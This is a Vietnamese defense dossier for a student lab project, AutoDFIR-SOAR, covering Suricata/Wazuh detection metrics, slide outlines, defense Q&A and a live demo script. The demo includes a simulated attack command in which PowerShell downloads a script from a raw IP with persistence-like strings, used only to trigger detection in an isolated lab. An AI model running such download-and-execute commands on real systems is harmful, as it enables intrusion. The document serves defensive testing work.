# Hồ sơ Tổng kết & Bảo vệ Project 3 (Mốc 6 — AutoDFIR-SOAR)

Tài liệu này tổng hợp toàn bộ chỉ số định lượng đã kiểm chứng từ **Mốc 1 đến Mốc 5**, đề cương báo cáo cuối kỳ **Project 3 (Giai đoạn 1)**, dàn ý slide bảo vệ + câu hỏi phản biện dự kiến và kịch bản **Live Demo End-to-End** trên Lab VirtualBox.

---

## 1. Bảng Tổng hợp Chỉ số Định lượng Toàn Dự án (Mốc 1–5)

| Nhóm chỉ số | Hạng mục đo kiểm | Kết quả Thực nghiệm Đã xác thực | Nguồn Đối chiếu |
| :--- | :--- | :--- | :--- |
| **Quy mô Ruleset** | Suricata Custom Rules | `8` luật hành vi (`SID 9000001–9000008`), nạp `53.703+` rules (`0 failed`, `0 skipped`); xác thực `8/8` SID qua M4–M5 | [suricata-rules/local.rules](../suricata-rules/local.rules), [milestone4_acceptance_report.md](milestone4_acceptance_report.md) |
| **Quy mô Ruleset** | Wazuh 3-Layer & YARA | `16` luật Wazuh 3 tầng (`100100–100301` với `<global_frequency />`, `8523` tổng rules nạp sạch) + `4` luật YARA | [local_rules.xml](../wazuh-configs/rules/local_rules.xml), [rules.yar](../dfir-server/yara-rules/rules.yar) |
| **Phân tách Mạng** | Firewall pfSense VLAN 10 -> VLAN 99 | Cổng `1514`, `8000` `TcpTestSucceeded: True`; cổng `22`, `443` bị chặn (`False`); khớp `12/12` alert SPAN M4 | [m4_evidence/02_services_agent.txt](../m4_evidence/02_services_agent.txt) |
| **Phát hiện (M5)** | Detection Rate (6 Kịch bản Tấn công) | **`6/6 = 100%`** (`T1059.001`, `T1105`, `T1046`, `T1021.002`, `T1071.004`, `T1573.002`, `T1547.001` Atomic Red Team) | [milestone5_evaluation_report.md](milestone5_evaluation_report.md) |
| **Lọc nhiễu NIDS** | Rule `100219` (`level 0`) | Triệt **`10/10`** cảnh báo ET INFO trùng (`2033355`, `2071744`), giảm **`24.4%`** tổng alert NIDS (`10/41`) và **`66.7%`** ET Open | [eve_m5.jsonl](../m5_evidence/eve_m5.jsonl), [wazuh_m5.jsonl](../m5_evidence/wazuh_m5.jsonl) |
| **Chống Cô lập Nhầm** | Benign Baseline (`10` vòng, `13m09s`) | NIDS FPR = **`0%`** (`0/41`); False Containment = **`0%`** (`0` AR); Containment Precision = **`2/2 = 100%`** (chặn được `10` alert `100101` của `curl.exe` khỏi cô lập nhầm) | [milestone5_evaluation_report.md](milestone5_evaluation_report.md) |
| **Độ trễ Đường ống** | NIDS -> SIEM (`Suricata -> Wazuh`) | `31` mẫu cùng đồng hồ Ubuntu: Min **`21 ms`**, Avg **`625 ms`**, Max **`1.659 ms`** | [eval_m5_metrics.py](scripts/eval_m5_metrics.py) |
| **MTTR Phản ứng** | `100100` (`PID 5316`) & `100300` (`PID 1364`) | `MTTD + Dispatch`: **`1.05 s`** (`1.08 s` / `1.02 s`); `Time-to-Contain`: **`~2.5 s`** (`<= 2.76 s` / `<= 2.22 s`); `Alert -> Custody + YARA + Telegram`: **`23.83 s`** (`24.86 s` / `22.80 s`) | [custody 095329](../m5_evidence/custody_Case_WIN10-VICTIM_20261213_095329_2417fd.json), [custody 101120](../m5_evidence/custody_Case_WIN10-VICTIM_20261213_101120_e6fef0.json) |
| **Pháp chứng & Custody** | Toàn vẹn chứng cứ & YARA | **`2/2` (`100%`) `SHA-256 VERIFIED`**, trung bình `224.51 MiB` `.dmp` nén còn `80.13 MiB` `.zip` (`29` files/case), YARA khớp trên `.dmp` & Telegram `sent` | [milestone5_evaluation_report.md](milestone5_evaluation_report.md) |
| **Tài nguyên Lab** | Cấu hình rút gọn RAM (`5 GB` Ubuntu) | `3.0 GiB / 4.8 GiB` RAM (`1.8 GiB` khả dụng), Swap `256 KiB / 2.0 GiB`, Suricata peak `552.0 MiB`, `5/5` dịch vụ `active` | [resources_m5.txt](../m5_evidence/resources_m5.txt) |

---

## 2. Đề cương Báo cáo Tổng kết Project 3 (5 Chương)

| Chương | Nội dung chính cần trình bày | Tài liệu Nguồn trong Repository |
| :---: | :--- | :--- |
| **Chương 1: Mở đầu & Bài toán** | Đặt vấn đề khoảng trống MTTR và mất chứng cứ khả biến (Volatile Memory) trước Fileless/PowerShell; mục tiêu 2 giai đoạn; phạm vi Project 3 (End-to-End MVP). | [PROJECT_CONTEXT.md](../PROJECT_CONTEXT.md), [README.md](../README.md) |
| **Chương 2: Thiết kế Kiến trúc & Hạ tầng** | Mô hình 3 VM phân tách `LAN_VLAN10` / `SOC_VLAN99` qua `pfSense`, Port Mirroring `SPAN_LINK`, kênh quản trị OOBM `192.168.56.10`, sơ đồ hạ tầng và nguyên tắc **Selective Containment** (`1514`, `1515`, `8000`). | [01_network_vlan_topology.svg](diagrams/01_network_vlan_topology.svg), [milestone4_pfsense_suricata.md](milestone4_pfsense_suricata.md), [milestone4_acceptance_report.md](milestone4_acceptance_report.md) |
| **Chương 3: Phát hiện Hành vi & Tương quan Đa nguồn** | Bộ 8 luật Suricata theo MITRE ATT&CK; kiến trúc 3 tầng Wazuh (`1001xx`, `1002xx` + `100219`, `100300` với `<global_frequency />`); bài học xử lý xung đột `agent 000` vs `001`. | [02_detection_correlation_pipeline.svg](diagrams/02_detection_correlation_pipeline.svg), [milestone5_ruleset_overview.md](milestone5_ruleset_overview.md), [local_rules.xml](../wazuh-configs/rules/local_rules.xml), [local.rules](../suricata-rules/local.rules) |
| **Chương 4: Tự động hóa SOAR & Live DFIR** | Cơ chế Active Response qua `STDIN` (`dfir-triage.cmd` / `.ps1`), trình tự `netsh advfirewall`, `procdump64.exe` + 5 nhóm artifact, nén `.zip`, kiểm định `SHA-256`, quét YARA (`dfir_receiver.py`) và cảnh báo Telegram; kèm biểu đồ kiến trúc & tuần tự. | [03_soar_dfir_architecture.svg](diagrams/03_soar_dfir_architecture.svg), [04_soar_dfir_sequence.svg](diagrams/04_soar_dfir_sequence.svg), [dfir-triage.ps1](../endpoint-dfir/scripts/dfir-triage.ps1), [dfir_receiver.py](../dfir-server/dfir_receiver.py) |
| **Chương 5: Thực nghiệm, Đánh giá & Hướng phát triển** | Kết quả M4 (`12/12`) và M5 (`6/6` kịch bản gồm Atomic Red Team + 10 vòng Benign); phân tích `FPR`, `MTTR`, lọc nhiễu `100219`, tài nguyên `5 GB RAM`, 4 hạn chế thực tế và lộ trình Giai đoạn 2 (Đồ án Tốt nghiệp: `WinPmem` Full RAM, `Volatility 3` tự động, Risk Scoring). | [milestone5_evaluation_report.md](milestone5_evaluation_report.md), [eval_m5_metrics.py](scripts/eval_m5_metrics.py), `m4_evidence/`, `m5_evidence/` |

---

## 3. Dàn ý Slide Bảo vệ (12 Slide — 10–12 phút) & Câu hỏi Phản biện

### 3.1. Cấu trúc 12 Slide

| Slide | Tiêu đề | Trọng tâm Trình bày & Số liệu / Hình ảnh |
| :---: | :--- | :--- |
| 1 | **Trang bìa** | Tên đề tài `AutoDFIR-SOAR`, SV Nguyễn Hùng Quang (`20235618`, SoICT - HUST), GVHD & Mentor |
| 2 | **Bài toán & Động lực** | Khoảng trống MTTR ở SOC truyền thống và rủi ro mất bằng chứng RAM (Fileless PowerShell, LOLBins) |
| 3 | **Mục tiêu & Lộ trình 2 Giai đoạn** | GĐ1 Project 3 (End-to-End MVP + Process Dump) -> GĐ2 ĐATN (WinPmem Full RAM + Volatility 3 Python Engine) |
| 4 | **Kiến trúc Hạ tầng 3 VM & VLAN/SPAN** | Chèn [01_network_vlan_topology.svg](diagrams/01_network_vlan_topology.svg); nhấn mạnh Firewall ACL pfSense & kênh OOBM |
| 5 | **Kiến trúc Phát hiện 3 Tầng** | Chèn [02_detection_correlation_pipeline.svg](diagrams/02_detection_correlation_pipeline.svg); 8 Suricata SID + 16 Wazuh rules (`<global_frequency />`) |
| 6 | **Luồng SOAR & Live DFIR Khép kín** | Chèn [03_soar_dfir_architecture.svg](diagrams/03_soar_dfir_architecture.svg) & [04_soar_dfir_sequence.svg](diagrams/04_soar_dfir_sequence.svg); nhấn mạnh Selective Containment + Custody |
| 7 | **Công nghệ & Thành phần Triển khai** | Sysmon64, Wazuh 4.14, Suricata 8.0.8 (`detect.profile: low`), `procdump64`, FastAPI + YARA + Telegram |
| 8 | **Kịch bản Thực nghiệm (M4 & M5)** | 6 kịch bản tấn công (gồm Atomic Red Team `T1547.001`) + Staging vô hại `10.0.2.2` + 10 vòng Benign Baseline (`49m19s`) |
| 9 | **Kết quả 1: Detection Rate & Lọc nhiễu** | `6/6 = 100%` phát hiện; `100219` giảm `24.4%` alert NIDS; `0%` NIDS FPR; `0%` cô lập nhầm trên `10` alert `100101` |
| 10 | **Kết quả 2: MTTR, Custody & Tài nguyên** | `MTTD+Dispatch 1.05 s`, `Time-to-Contain ~2.5 s`, `Alert->Custody 23.83 s`, `2/2 SHA-256 VERIFIED`, Ubuntu `3.0/4.8 GiB` RAM |
| 11 | **Khó khăn Kỹ thuật & Hạn chế** | `<global_frequency />` cho cross-agent, `TimeoutStartSec=300`, điều chỉnh `100101` / `9000003` và đồng bộ YARA server |
| 12 | **Demo & Kế hoạch Giai đoạn 2 (ĐATN)** | Demo video/live theo kịch bản mục 4; định hướng WinPmem + Volatility 3 + Risk Scoring |

### 3.2. Năm Câu hỏi Phản biện Dự kiến

1. **Tại sao không ngắt hẳn card mạng (`Disable-NetAdapter`) khi cô lập mà phải cấu hình `netsh advfirewall` cho phép `1514/1515/8000`?**
   - Ngắt card mạng làm đứt luôn kết nối quản trị từ Wazuh Manager và chặn đường đẩy file memory dump (`.dmp`/`.zip` ~80 MiB) về DFIR Server. **Selective Containment** vừa khóa toàn bộ C2/Lateral Movement (`ping 8.8.8.8` -> `General failure`), vừa giữ kênh hẹp duy nhất về `192.168.99.10` để hoàn tất thu thập chứng cứ và có thể gỡ cô lập tự động.
2. **Tại sao Project 3 dùng `procdump64.exe` theo `PID` thay vì dump toàn bộ RAM ngay từ đầu?**
   - Giai đoạn 1 tập trung chứng minh tính khả thi của vòng khép kín SOAR + Chain of Custody trong giới hạn tài nguyên Lab 1 máy (`~225 MiB` `.dmp`, nén còn `~80 MiB` `.zip`, upload dưới `25 giây`). Full RAM (4–8 GB/ảnh) cùng phân tích `Volatility 3` là mục tiêu nâng cấp trọng tâm ở Giai đoạn 2 (ĐATN).
3. **Điểm kỹ thuật khó nhất khi viết Cross-Correlation trên Wazuh là gì?**
   - Từ Wazuh 3.11+, thẻ `<if_matched_group>` mặc định chỉ gom sự kiện trong **cùng `agent.id`**. Trong khi đó log Suricata đi vào `agent 000` (Manager) còn Sysmon đi vào `agent 001` (`WIN10-VICTIM`), khiến `100300` không nổ ở lần thử đầu tiên dù 2 cảnh báo chỉ cách nhau 1 giây. Bổ sung `<global_frequency />` giúp `wazuh-analysisd` tương quan chéo qua nhiều agent và giải quyết triệt để lỗi này.
4. **Trong Benign Baseline phát sinh `10` cảnh báo `100101` với `curl.exe` — hệ thống xử lý thế nào để không cô lập nhầm, và hướng tinh chỉnh?**
   - Nhờ kiến trúc 3 tầng: `100101` ở mức `7` (chỉ giám sát), chỉ khi hội tụ với tín hiệu mạng `autodfir_nids` trong `60 giây` qua `100300` (`level 12`) mới kích hoạt Active Response nên `False Containment = 0%`. Hướng tinh chỉnh tiếp theo là thu hẹp `100101` chỉ bắt `curl`/`iwr` khi tải phần mở rộng nguy hiểm hoặc nối tới IP trần, và thu hẹp `SID 9000003` đích về `$HOME_NET` (hoặc loại cổng `80,443`).
5. **Tại sao `AutoDFIR_PowerShell_Obfuscation_Memory` vẫn khớp trên `proc_1364.dmp` dù Case 2 không dùng `-EncodedCommand`?**
   - Khi `powershell.exe` chạy, CLR nạp `System.Management.Automation.dll` vào bộ nhớ tiến trình, trong đó chứa sẵn các chuỗi phản chiếu nội bộ như `Invoke-Expression`, `AmsiUtils`, `Reflection.Assembly` nên thỏa mãn ngưỡng `2 of them` của rule YARA. Đây là hạn chế đã ghi nhận để ở Giai đoạn 2 nâng điều kiện YARA kết hợp thêm ngữ cảnh/bộ lọc DLL hợp lệ.

---

## 4. Kịch bản Live Demo End-to-End (8–10 phút)

### 4.1. Chuẩn bị trước Giờ Demo (5 phút trước khi trình bày)

1. **`[Máy Host - Windows]`**:
   - Đảm bảo 3 VM đang ở trạng thái sạch (khôi phục từ bộ Snapshot M4/M5 nếu vừa test trước đó).
   - Khởi động **`pfSense-FW`** và **`Ubuntu-Wazuh-SOC`** ở chế độ **Start without GUI (Headless Start)**, khởi động **`WIN10-VICTIM`** ở chế độ bình thường.
   - Mở PowerShell tạo staging file tạm (nếu chưa có) và bật HTTP Staging Server lắng nghe trên `127.0.0.1:8080`:

```powershell
$stageDir = Join-Path $env:TEMP "autodfir_m5_stage"
New-Item -ItemType Directory -Path $stageDir -Force | Out-Null
@'
$AutoDfirMarker = "AUTODFIR_SMOKE_TEST_MARKER_2026"
Write-Output "Staging payload executed in PID $PID"
Start-Sleep -Seconds 35
'@ | Set-Content -Path (Join-Path $stageDir "stage.ps1") -Encoding ASCII
python -m http.server 8080 --bind 127.0.0.1 --directory $stageDir
```

2. **`[Máy ảo Ubuntu-Wazuh-SOC - SSH]`** (`ssh socadmin@192.168.56.10`):
   - Kiểm tra 5 dịch vụ, trạng thái Agent `001` và cổng `8000`:

```bash
systemctl is-active wazuh-indexer wazuh-manager suricata dfir-receiver span-nic-setup
sudo /var/ossec/bin/agent_control -l
curl -s http://192.168.56.10:8000/health | python3 -m json.tool
```

### 4.2. Trình tự Biểu diễn Trực tiếp (8 phút)

1. **Phần 1 (2 phút) — Xác minh Phân tách Mạng pfSense VLAN 10 -> VLAN 99:**
   - **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`** (PowerShell Administrator):

```powershell
Test-NetConnection 192.168.99.10 -Port 1514 | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 8000 | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 22   | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 443  | Select-Object RemotePort, TcpTestSucceeded
```

   - Kết quả kỳ vọng: `1514`, `8000` trả về `True`; `22`, `443` trả về `False`.

2. **Phần 2 (5 phút) — Demo Trọng tâm: Cross-Correlation `100300` -> Selective Containment -> Live DFIR -> Telegram:**
   - **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`**: Thực thi chuỗi lệnh giả lập tải payload HTTP từ Raw IP `10.0.2.2:8080` (giữ tiến trình sống 35 giây để `procdump64.exe` thu thập RAM):

```powershell
powershell.exe -NoProfile -Command '$r = Invoke-WebRequest -Uri "http://10.0.2.2:8080/stage.ps1" -UseBasicParsing; $AutoDfirMarker = "AUTODFIR_SMOKE_TEST_MARKER_2026"; $s = "Start-BitsTransfer CurrentVersion\Run"; Write-Output "Correlated PID: $PID"; Start-Sleep -Seconds 35'
```

   - Chờ `3–5 giây` sau khi thấy `Correlated PID: <PID>`, kiểm tra ngay cô lập mạng trên **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`**:

```powershell
ping 8.8.8.8 -n 2
Test-NetConnection 192.168.99.10 -Port 8000 | Select-Object RemotePort, TcpTestSucceeded
```

   - Kết quả kỳ vọng: `ping 8.8.8.8` báo `General failure`; cổng `8000` về SOC vẫn `True`.
   - **`[Máy ảo Ubuntu-Wazuh-SOC - SSH]`**: Đối chiếu cảnh báo tương quan `100300` và hồ sơ Custody vừa nhận trong `~25 giây`:

```bash
sudo grep -a '"id":"100300"' /var/ossec/logs/alerts/alerts.json | tail -n 1 | jq '{ts: .timestamp, rule: .rule.id, lvl: .rule.level, desc: .rule.description}'
ls -lt /var/dfir_evidence/ | head -n 3
```

   - Mở Telegram trên điện thoại hoặc máy Host trình chiếu tin nhắn báo cáo sự cố (`SHA-256 VERIFIED` + danh sách YARA rule khớp trên `proc_<PID>.dmp`).

3. **Phần 3 (1 phút) — Khôi phục Trạng thái Mạng cho Endpoint:**
   - **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`**:

```powershell
powershell.exe -ExecutionPolicy Bypass -File C:\DFIR_Tools\dfir-unisolate.ps1
ping 8.8.8.8 -n 2
```

### 4.3. Phương án Dự phòng (Nếu Sự cố Mạng/Tài nguyên khi Thuyết trình)

- Nếu phòng bảo vệ mất kết nối hoặc RAM Host không đủ chạy đồng thời 3 VM, trình chiếu trực tiếp:
  1. Bộ 4 sơ đồ chuyên biệt: [01_network_vlan_topology.svg](diagrams/01_network_vlan_topology.svg), [02_detection_correlation_pipeline.svg](diagrams/02_detection_correlation_pipeline.svg), [03_soar_dfir_architecture.svg](diagrams/03_soar_dfir_architecture.svg), [04_soar_dfir_sequence.svg](diagrams/04_soar_dfir_sequence.svg).
  2. Bộ log đối chứng đã kiểm định trong `m4_evidence/` và `m5_evidence/` (chạy trực tiếp `python D:\AutoDFIR-SOAR\docs\scripts\eval_m5_metrics.py --evidence-dir D:\AutoDFIR-SOAR\m5_evidence` trên **`[Máy Host - Windows]`**).
  3. Ảnh chụp màn hình thực tế từ Mốc 3–5 (Telegram Bot Alert, `custody_metadata.json`, `Wazuh alerts.json`).
